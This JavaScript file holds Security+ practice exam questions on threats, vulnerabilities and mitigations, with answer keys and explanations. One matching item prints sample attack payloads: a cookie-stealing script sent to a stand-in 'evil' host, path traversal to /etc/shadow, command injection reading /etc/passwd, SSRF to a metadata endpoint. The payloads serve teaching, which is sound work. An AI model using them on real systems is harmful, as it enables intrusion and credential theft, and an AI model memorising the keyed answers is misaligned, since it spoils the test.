/* Domain 2 — Threats, Vulnerabilities, and Mitigations (22%): Q-038 … Q-078 */
(function () {
  const { mcq, multi, order, match } = window.SECPLUS_Q;
  const E = 'Easy', M = 'Medium', H = 'Hard';

  mcq(38, 2, E, 'Which threat actor is MOST likely motivated by political or social causes and often defaces websites or leaks data to make a statement?',
    ['Hacktivist', 'Hacktivists act for ideological causes.'],
    [['Organized crime', 'Organized crime is primarily financially motivated.'],
     ['Nation-state', 'Nation-states pursue espionage or strategic goals with high resources.'],
     ['Shadow IT', 'Shadow IT is employees using unapproved technology, usually without malicious intent.']]);

  mcq(39, 2, M, 'A threat actor has extensive funding, custom zero-day exploits and remains undetected in a defense contractor\'s network for 18 months. Which actor and attribute BEST fit?',
    ['Nation-state, advanced persistent threat (APT)', 'High sophistication, resources and long dwell time are hallmarks of state-sponsored APTs.'],
    [['Unskilled attacker using public scripts', 'Unskilled attackers lack zero-days and stealth.'],
     ['Insider threat acting on a grudge', 'Insiders already have access and rarely develop custom zero-days.'],
     ['Hacktivist seeking publicity', 'Hacktivists want visibility, not 18 months of silence.']]);

  mcq(40, 2, E, 'Employees in a department subscribe to an unapproved cloud file-sharing service to work around slow IT approvals. What is this called?',
    ['Shadow IT', 'Technology used without IT approval or oversight.'],
    [['Insider threat', 'An insider threat implies malicious or negligent harm; this is unsanctioned tooling.'],
     ['Supply chain attack', 'Supply chain attacks compromise a vendor to reach the target.'],
     ['Watering-hole attack', 'Compromising a site that victims visit.']]);

  match(41, 2, M, 'PBQ — Match each threat actor to its MOST likely primary motivation.', [
    ['Nation-state', 'Espionage', 'States seek intelligence, strategic or military advantage.'],
    ['Organized crime', 'Financial gain', 'Ransomware, fraud and data sale are profit-driven.'],
    ['Hacktivist', 'Philosophical/political beliefs', 'Acts to promote a cause.'],
    ['Disgruntled insider', 'Revenge', 'Grievance against the employer.'],
    ['Competitor', 'Data exfiltration of trade secrets', 'Corporate espionage for competitive advantage.'],
  ], ['Chaos', 'Blackmail'], 'Motivation helps predict targets and TTPs during threat modeling.');

  mcq(42, 2, M, 'An attacker calls the help desk pretending to be a regional VP traveling abroad who urgently needs a password reset. Which social engineering principles are MOST evident?',
    ['Authority and urgency', 'Impersonating an executive (authority) with a time pressure (urgency).'],
    [['Scarcity and familiarity', 'Nothing is scarce, and there is no prior relationship.'],
     ['Consensus and trust', 'No social proof ("everyone else did it") is used.'],
     ['Intimidation and scarcity', 'There is no explicit threat or limited supply.']]);

  match(43, 2, E, 'PBQ — Match each social engineering attack to its description.', [
    ['Fraudulent SMS with a malicious link', 'Smishing', 'SMS + phishing.'],
    ['Phone call impersonating the bank fraud team', 'Vishing', 'Voice + phishing.'],
    ['Targeted email to the CFO requesting a wire transfer', 'Whaling', 'Phishing aimed at senior executives.'],
    ['Infected USB drives left in the parking lot', 'Baiting', 'Leaving infected media for curious victims.'],
    ['Following an employee through a badge door', 'Tailgating', 'Physical entry behind an authorized person (piggybacking if they consent).'],
  ], ['Pharming', 'Pretexting'], 'Know the delivery channel and the target for each variation.');

  mcq(44, 2, M, 'Finance receives an email from what appears to be a trusted supplier\'s real mailbox, asking to update banking details for future invoices. The supplier\'s account had been compromised. Which attack is this?',
    ['Business email compromise (BEC)', 'BEC uses compromised or spoofed business accounts to redirect payments.'],
    [['Typosquatting', 'Typosquatting uses a look-alike domain; this came from the real mailbox.'],
     ['Watering hole', 'No website is involved.'],
     ['Credential stuffing', 'Stuffing is reuse of breached credentials against logins; it may have caused the compromise but the attack observed is BEC.']]);

  mcq(45, 2, M, 'Malware encrypts files on a file server and displays a note demanding cryptocurrency. Which control BEST ensures recovery without paying?',
    ['Offline/immutable backups that are regularly tested', 'Backups ransomware cannot reach allow restoration; testing proves they work.'],
    [['Full-disk encryption', 'FDE protects against theft of the drive, not encryption by malware running on the system.'],
     ['A stronger password policy', 'May reduce initial access but does not recover encrypted data.'],
     ['DLP', 'DLP prevents exfiltration, not encryption.']]);

  match(46, 2, M, 'PBQ — Match each malware type to its defining behavior.', [
    ['Self-propagates across a network without user action', 'Worm', 'Worms spread automatically by exploiting services.'],
    ['Appears to be legitimate software but contains a hidden payload', 'Trojan', 'Disguised as something useful.'],
    ['Executes when a specific date or condition is met', 'Logic bomb', 'Dormant until a trigger fires.'],
    ['Hides itself and other malware by modifying the OS kernel', 'Rootkit', 'Kernel-level concealment.'],
    ['Records every key pressed', 'Keylogger', 'Captures keystrokes to steal credentials.'],
    ['Runs entirely in memory using built-in tools like PowerShell', 'Fileless malware', 'Leaves few disk artifacts; living off the land.'],
  ], ['Spyware', 'Bloatware'], 'Malware type is about mechanism: propagation, disguise, trigger, concealment or collection.');

  mcq(47, 2, H, 'EDR shows powershell.exe launched by winword.exe with a Base64-encoded command that downloads and executes code in memory. No new files appear on disk. Which BEST describes this?',
    ['Fileless malware delivered via a malicious macro', 'Office spawning encoded PowerShell that runs in memory is a classic fileless pattern.'],
    [['A logic bomb', 'There is no time or condition trigger.'],
     ['A worm', 'There is no self-propagation.'],
     ['Bloatware', 'Bloatware is unwanted preinstalled software.']]);

  mcq(48, 2, E, 'Which attack sends more traffic than a target can handle from MANY compromised systems at once?',
    ['Distributed denial-of-service (DDoS)', 'Many sources (a botnet) overwhelm the target.'],
    [['On-path attack', 'Intercepts traffic rather than flooding it.'],
     ['Replay attack', 'Re-sends captured valid traffic.'],
     ['Privilege escalation', 'Gains higher permissions on a host.']]);

  mcq(49, 2, H, 'An attacker sends small DNS queries with a spoofed source IP of the victim to open resolvers, which send large responses to the victim. What is this?',
    ['Amplified reflected DDoS', 'Spoofing makes resolvers reflect traffic, and small queries trigger large answers (amplification).'],
    [['DNS cache poisoning', 'Poisoning corrupts resolver records; it is not a flood.'],
     ['Domain hijacking', 'Hijacking takes over domain registration.'],
     ['DNS tunneling', 'Tunneling encodes data in DNS for C2/exfiltration.']]);

  mcq(50, 2, M, 'An attacker on the same Wi-Fi network broadcasts gratuitous ARP replies mapping the gateway IP to their MAC address. What attack is this enabling?',
    ['On-path (man-in-the-middle) attack via ARP poisoning', 'Victims send gateway traffic to the attacker, who can read/modify it.'],
    [['MAC flooding', 'MAC flooding fills a switch CAM table to force flooding.'],
     ['Evil twin', 'An evil twin is a rogue AP with the same SSID.'],
     ['Bluejacking', 'Unsolicited Bluetooth messages.']]);

  mcq(51, 2, M, 'A captured authentication exchange is retransmitted later to gain access. Which control BEST prevents this?',
    ['Timestamps/nonces with session tokens that expire', 'Unique, time-bound values make captured messages invalid when reused.'],
    [['Longer passwords', 'The captured message is reused as-is; password length does not matter.'],
     ['Port security', 'Port security limits MAC addresses on switch ports.'],
     ['Data masking', 'Masking hides data in displays or non-production copies.']]);

  match(52, 2, H, 'PBQ — Identify the application attack from each payload.', [
    ["username=admin'-- &password=x", 'SQL injection', 'The quote and comment alter the SQL query logic.'],
    ['<script>fetch("//evil/?c="+document.cookie)</script> in a comment field', 'Cross-site scripting (XSS)', 'Script injected into a page executes in other users\' browsers.'],
    ['GET /download?file=../../../../etc/shadow', 'Directory traversal', 'Walks up the file system.'],
    ['<img src="https://bank/transfer?to=evil&amt=5000"> on an attacker page', 'Cross-site request forgery (CSRF)', 'Forces the victim\'s authenticated browser to make a request.'],
    ['url=http://169.254.169.254/latest/meta-data/iam/', 'Server-side request forgery (SSRF)', 'Server is made to request an internal metadata endpoint.'],
    ['; cat /etc/passwd appended to a ping form field', 'Command injection', 'Shell metacharacters execute OS commands.'],
  ], ['Buffer overflow'], 'Recognize the attack by its payload signature and by WHO executes it (database, browser, server or OS shell).');

  multi(53, 2, M, 'Which TWO controls BEST mitigate stored cross-site scripting? (Choose two.)',
    [['Context-aware output encoding', 'Correct. Encoding turns <script> into harmless text when rendered.'],
     ['Content Security Policy (CSP) restricting script sources', 'Correct. Blocks inline and untrusted scripts even if injection occurs.']],
    [['Parameterized SQL queries', 'Stops SQL injection, not XSS.'],
     ['Full-disk encryption', 'Irrelevant to browser script execution.'],
     ['Increasing password complexity', 'Does not stop script injection.']]);

  mcq(54, 2, H, 'A C program copies user input into a 64-byte stack buffer using strcpy(). Testers overwrite the return address. Which mitigation directly prevents the injected stack code from running?',
    ['Data Execution Prevention (DEP/NX)', 'Marks stack/heap non-executable so injected shellcode cannot run.'],
    [['Input whitelisting in the WAF', 'A WAF filters HTTP payloads; it may not see this input and does not change memory permissions.'],
     ['TLS 1.3', 'Encrypts data in transit only.'],
     ['Code signing', 'Proves who published the binary, not memory safety.']],
    'Defense in depth for memory bugs: bounds-checked functions, ASLR, DEP/NX, stack canaries, and memory-safe languages.');

  mcq(55, 2, M, 'Two threads check whether a file exists and then write to it; an attacker swaps the file for a symlink between the check and the write. What vulnerability is this?',
    ['Race condition (TOCTOU)', 'Time-of-check to time-of-use: state changes between check and use.'],
    [['Memory leak', 'Memory leaks are about unreleased allocations.'],
     ['Integer overflow', 'An arithmetic wrap-around.'],
     ['Directory traversal', 'Uses ../ to escape paths.']]);

  mcq(56, 2, E, 'A vulnerability is exploited before the vendor is aware of it or has released a patch. What is it called?',
    ['Zero-day', 'No patch exists ("zero days" to fix it).'],
    [['Legacy vulnerability', 'Affects end-of-life software that no longer gets patches.'],
     ['Misconfiguration', 'A setting error, not a code flaw.'],
     ['False positive', 'A scanner reporting a vulnerability that does not exist.']]);

  mcq(57, 2, M, 'An attacker compromised a widely used software vendor\'s build server and inserted a backdoor into a signed update that thousands of customers installed. What type of attack is this?',
    ['Supply chain attack', 'The attacker targets a trusted supplier to reach its customers.'],
    [['Watering-hole attack', 'Watering holes compromise websites, not build systems.'],
     ['Privilege escalation', 'Describes gaining higher rights on a system.'],
     ['Typosquatting', 'Relies on look-alike names.']]);

  mcq(58, 2, M, 'A smartphone user installs an app from an unofficial website rather than the official store. What is this practice called, and what is the PRIMARY risk?',
    ['Sideloading; apps bypass store vetting and may contain malware', 'Sideloaded apps do not go through store security review.'],
    [['Jailbreaking; voids the warranty only', 'Jailbreaking removes OS restrictions, and the risk is security, not only warranty.'],
     ['Tethering; exhausts the data plan', 'Tethering shares the network connection.'],
     ['Geofencing; tracks location', 'Geofencing is a location-based policy.']]);

  mcq(59, 2, H, 'A VM exploit lets an attacker break out of a guest and execute code on the hypervisor, affecting other tenants. What is this called?',
    ['VM escape', 'Breaking isolation from guest to host.'],
    [['VM sprawl', 'Unmanaged proliferation of VMs.'],
     ['Resource reuse', 'Data left in reallocated memory/disk.'],
     ['Container drift', 'Running containers diverging from their images.']]);

  mcq(60, 2, M, 'A cloud storage bucket containing customer records was readable by "Everyone". Which vulnerability category does this fall under?',
    ['Misconfiguration', 'The service works as designed but was configured insecurely.'],
    [['Zero-day', 'No unknown software flaw was exploited.'],
     ['Cryptographic weakness', 'No cipher was broken.'],
     ['Firmware vulnerability', 'No device firmware is involved.']]);

  mcq(61, 2, E, 'An organization still runs Windows Server 2008 for a critical application. The vendor no longer issues security patches. What term describes this?',
    ['End-of-life (legacy) system', 'No vendor support means unpatched vulnerabilities accumulate.'],
    [['Zero-day', 'Known vulnerabilities, not unknown ones, are the main issue.'],
     ['Sandboxed system', 'Sandboxing is an isolation technique.'],
     ['Hardened system', 'Hardening reduces attack surface; EOL increases risk.']]);

  match(62, 2, M, 'PBQ — Match each wireless attack to its description.', [
    ['Rogue AP broadcasting the same SSID as the corporate network', 'Evil twin', 'Clients connect to the attacker thinking it is legitimate.'],
    ['Flood of 802.11 deauthentication frames', 'Deauthentication attack', 'Forces clients off to capture handshakes or cause DoS.'],
    ['Brute-forcing the 8-digit PIN on a home router', 'WPS attack', 'WPS PIN design flaw allows quick brute force.'],
    ['Overpowering the RF channel with noise', 'Jamming', 'Physical-layer denial of service.'],
    ['Unauthorized AP plugged into a wall port by an employee', 'Rogue access point', 'An unsanctioned AP bypasses perimeter controls.'],
  ], ['Bluesnarfing'], 'Wireless defenses: WPA3/SAE, 802.1X, WIDS/WIPS, disable WPS, 802.11w management frame protection.');

  mcq(63, 2, H, 'Indicators: a user logs in from New York at 09:02 and from Singapore at 09:15. Which indicator is this?',
    ['Impossible travel', 'Physically impossible to move between locations that quickly.'],
    [['Concurrent session usage', 'Related, but the defining feature here is geographic distance in a short time.'],
     ['Resource consumption', 'About CPU/bandwidth anomalies.'],
     ['Blocked content', 'Refers to filtered web or email content.']]);

  multi(64, 2, M, 'Which THREE are common indicators that an account may be compromised? (Choose three.)',
    [['Account lockouts the user did not cause', 'Correct. Suggests someone else is guessing passwords.'],
     ['Logins at unusual hours from new geolocations', 'Correct. Out-of-character access patterns.'],
     ['Missing or modified logs', 'Correct. Attackers tamper with logs to cover tracks.']],
    [['A scheduled patch reboot', 'A normal, expected event.'],
     ['A certificate renewed by the CA', 'Routine PKI operation.']]);

  mcq(65, 2, M, 'Which mitigation technique limits the ability of an attacker to move from a compromised workstation VLAN to the database servers?',
    ['Segmentation with ACLs between zones', 'Separating networks and restricting traffic limits lateral movement.'],
    [['Patching the workstation', 'Fixes one vulnerability but does not restrict network movement.'],
     ['Using SHA-256', 'A hash algorithm does not control network paths.'],
     ['Encrypting backups', 'Protects backups only.']]);

  match(66, 2, M, 'PBQ — Match each mitigation technique to its example.', [
    ['Only signed, pre-approved executables may run', 'Application allow list', 'Allow listing denies everything not explicitly approved.'],
    ['Disabling unused services and default accounts', 'Hardening', 'Reducing attack surface.'],
    ['Placing IoT devices on a separate VLAN', 'Segmentation', 'Separating systems with different risk.'],
    ['Removing local admin rights from standard users', 'Least privilege', 'Users get only the permissions they need.'],
    ['Decommissioning an unused server', 'Decommissioning', 'Removes the system and its attack surface entirely.'],
    ['Installing EDR and host firewall on laptops', 'Endpoint protection', 'Host-based controls detect/block threats.'],
  ], ['Isolation'], 'SY0-701 lists mitigation techniques: segmentation, access control, allow lists, isolation, patching, encryption, monitoring, least privilege, configuration enforcement, decommissioning and hardening.');

  mcq(67, 2, H, 'A developer accidentally committed an API key to a public GitHub repository and removed it in the next commit 10 minutes later. What should be done FIRST?',
    ['Revoke/rotate the key immediately', 'The key is in git history and was likely scraped by bots within minutes; removing the commit does not undo exposure.'],
    [['Rewrite git history to remove the commit', 'Useful later, but the key must be considered compromised first.'],
     ['Make the repository private', 'Copies may already exist; the key is still valid.'],
     ['Wait to see whether there is suspicious usage', 'Waiting increases exposure time.']]);

  mcq(68, 2, E, 'An attacker tries every word in a dictionary against a single user account. What attack is this?',
    ['Dictionary (brute-force) attack', 'Trying many candidate passwords against one account.'],
    [['Password spraying', 'Spraying tries few passwords across many accounts.'],
     ['Birthday attack', 'Exploits hash collisions.'],
     ['Downgrade attack', 'Forces use of weaker protocol versions.']]);

  mcq(69, 2, M, 'An on-path attacker forces a client and server to negotiate SSL 3.0 instead of TLS 1.3 so a known weakness can be exploited. What attack is this?',
    ['Downgrade attack', 'Forcing a weaker protocol/cipher version.'],
    [['Collision attack', 'Two inputs producing the same hash.'],
     ['Replay attack', 'Reusing captured traffic.'],
     ['Pass-the-hash', 'Reusing NTLM hashes for authentication.']]);

  mcq(70, 2, H, 'An attacker finds two different contracts that produce the same MD5 digest and gets a victim to sign one. The signature is then valid for the other. Which attack is this?',
    ['Collision (birthday) attack', 'Exploits the probability of finding two inputs with the same hash.'],
    [['Rainbow table attack', 'Rainbow tables reverse password hashes.'],
     ['Key stretching attack', 'Not an attack; key stretching is a defense.'],
     ['Side-channel attack', 'Uses timing, power or emissions.']]);

  mcq(71, 2, M, 'A website is compromised so that visitors from a specific industry are infected when they browse it. The attackers chose the site because their targets frequent it. What is this?',
    ['Watering-hole attack', 'Compromise a site the target group trusts and visits.'],
    [['Pharming', 'Pharming redirects users via DNS or hosts file manipulation.'],
     ['Spear phishing', 'Targeted email, not a compromised website.'],
     ['Brand impersonation', 'Copies a brand\'s look rather than compromising a real site.']]);

  mcq(72, 2, M, 'A user receives a pop-up claiming the PC is infected and to call a support number immediately. What is the BEST description?',
    ['Scareware/misinformation-driven social engineering', 'Fear and urgency push victims to call a fraudulent number.'],
    [['Ransomware', 'Nothing has been encrypted.'],
     ['Keylogger infection', 'A pop-up alone does not log keys.'],
     ['Legitimate antivirus alert', 'Real AV does not ask you to call a phone number.']]);

  mcq(73, 2, H, 'An attacker abuses an exposed SNMPv2 service using the community string "public" to read device configuration. Which is the BEST mitigation?',
    ['Migrate to SNMPv3 with authentication and encryption, and restrict access by ACL', 'v3 provides authPriv; ACLs limit who can query.'],
    [['Change the community string to "private"', 'Still cleartext and a well-known default.'],
     ['Move SNMP to TCP 22', 'Changing the port is obscurity, not security.'],
     ['Enable SNMP traps', 'Traps send alerts; they do not secure queries.']]);

  order(74, 2, M, 'PBQ — Order the typical phishing attack chain from first to last.', [
    ['Reconnaissance of targets via LinkedIn and the company website', 'Attackers gather names and email formats first.'],
    ['Register a look-alike domain and clone the login page', 'Infrastructure is prepared before delivery.'],
    ['Send the phishing email with the link', 'Delivery.'],
    ['Victim enters credentials on the fake page', 'Exploitation of the human.'],
    ['Attacker logs into the real mailbox and creates forwarding rules', 'Actions on objectives / persistence.'],
  ], 'Mapping attacks to a kill chain shows where controls (awareness training, DMARC, MFA, mailbox rule alerts) can break the chain.', [[1, 0, 2, 3, 4]]);

  mcq(75, 2, M, 'Which of the following BEST reduces the risk of firmware-level attacks on servers?',
    ['Secure Boot with signed firmware and regular vendor firmware updates', 'Verifies the boot chain and patches firmware flaws.'],
    [['Antivirus scans of the C: drive', 'AV in the OS cannot see firmware.'],
     ['Disabling USB ports', 'Helps against some vectors but does not verify firmware integrity.'],
     ['Using RAID 5', 'Availability, not integrity.']]);

  multi(76, 2, H, 'A security team wants to reduce the attack surface of a new Linux web server. Which THREE actions should they take? (Choose three.)',
    [['Remove compilers and unused packages', 'Correct. Fewer tools for an attacker and fewer vulnerable packages.'],
     ['Disable unused services and close their ports', 'Correct. Each open service is a potential entry point.'],
     ['Disable root SSH login and require key-based authentication', 'Correct. Hardens remote administration.']],
    [['Set all file permissions to 777 to avoid errors', 'Makes everything world-writable; the opposite of hardening.'],
     ['Disable the host firewall to simplify troubleshooting', 'Removes a layer of defense.']]);

  mcq(77, 2, E, 'A company\'s web servers are scanned and found to be vulnerable to Log4Shell. The vendor has issued a patch. What is the PRIMARY mitigation?',
    ['Apply the patch (upgrade the library)', 'Patching removes the root cause.'],
    [['Disable logging entirely', 'Breaks monitoring and does not fix the code.'],
     ['Increase firewall logging', 'Detects but does not fix.'],
     ['Purchase cyber insurance', 'Transfers financial risk; it is not a mitigation for the vulnerability.']]);

  mcq(78, 2, H, 'An attacker with a low-privilege shell exploits a kernel vulnerability to become root. What is this called?',
    ['Privilege escalation (vertical)', 'Moving from a normal user to a higher privilege level.'],
    [['Lateral movement', 'Moving to other systems at the same level.'],
     ['Pivoting', 'Using a compromised host to reach other networks.'],
     ['Horizontal privilege escalation', 'Accessing another user\'s resources at the same privilege level.']]);
})();
